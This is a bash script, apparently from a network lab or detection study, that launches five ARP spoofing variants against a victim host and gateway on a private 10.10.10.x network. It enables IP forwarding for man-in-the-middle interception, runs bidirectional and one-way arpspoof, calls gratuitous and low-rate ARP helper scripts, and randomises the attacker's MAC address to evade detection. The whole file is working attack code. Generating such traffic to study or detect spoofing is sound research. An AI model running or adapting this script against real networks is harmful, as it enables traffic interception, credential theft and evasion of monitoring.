#!/bin/bash
# usage: sudo bash run_attack.sh V1|V2|V3|V4|V5 <seconds>
VAR=$1; DUR=$2; IF=enp0s3; VIC=10.10.10.10; GW=10.10.10.1; ATTIP=10.10.10.66
DIR=/media/sf_arp/attacks
sysctl -w net.ipv4.ip_forward=1 > /dev/null
echo "start $(date +%s.%N) variant $VAR"
case $VAR in
  V1) timeout $DUR arpspoof -i $IF -t $VIC $GW > /dev/null 2>&1 &
      timeout $DUR arpspoof -i $IF -t $GW $VIC > /dev/null 2>&1 &
      wait ;;
  V2) timeout $DUR arpspoof -i $IF -t $VIC $GW > /dev/null 2>&1 ;;
  V3) python3 $DIR/gratuitous.py $DUR ;;
  V4) python3 $DIR/lowrate.py $DUR 30 ;;
  V5) ORIG=$(cat /sys/class/net/$IF/address)
      NEW=02:$(openssl rand -hex 5 | sed 's/../&:/g;s/:$//')
      ip link set $IF down; ip link set $IF address $NEW; ip link set $IF up; sleep 3
      ip -4 addr show $IF | grep -q "$ATTIP" || ip addr add $ATTIP/24 dev $IF
      sleep 1
      echo "randomized MAC $NEW"
      timeout $DUR arpspoof -i $IF -t $VIC $GW > /dev/null 2>&1 &
      timeout $DUR arpspoof -i $IF -t $GW $VIC > /dev/null 2>&1 &
      sleep 3
      if ! pgrep -x arpspoof > /dev/null; then
        echo "arpspoof died, using scapy fallback with the same random MAC"
        python3 $DIR/randmac.py $((DUR-4)) $NEW
      fi
      wait
      ip link set $IF down; ip link set $IF address $ORIG; ip link set $IF up; sleep 3
      ip -4 addr show $IF | grep -q "$ATTIP" || ip addr add $ATTIP/24 dev $IF ;;
esac
echo "end $(date +%s.%N)"
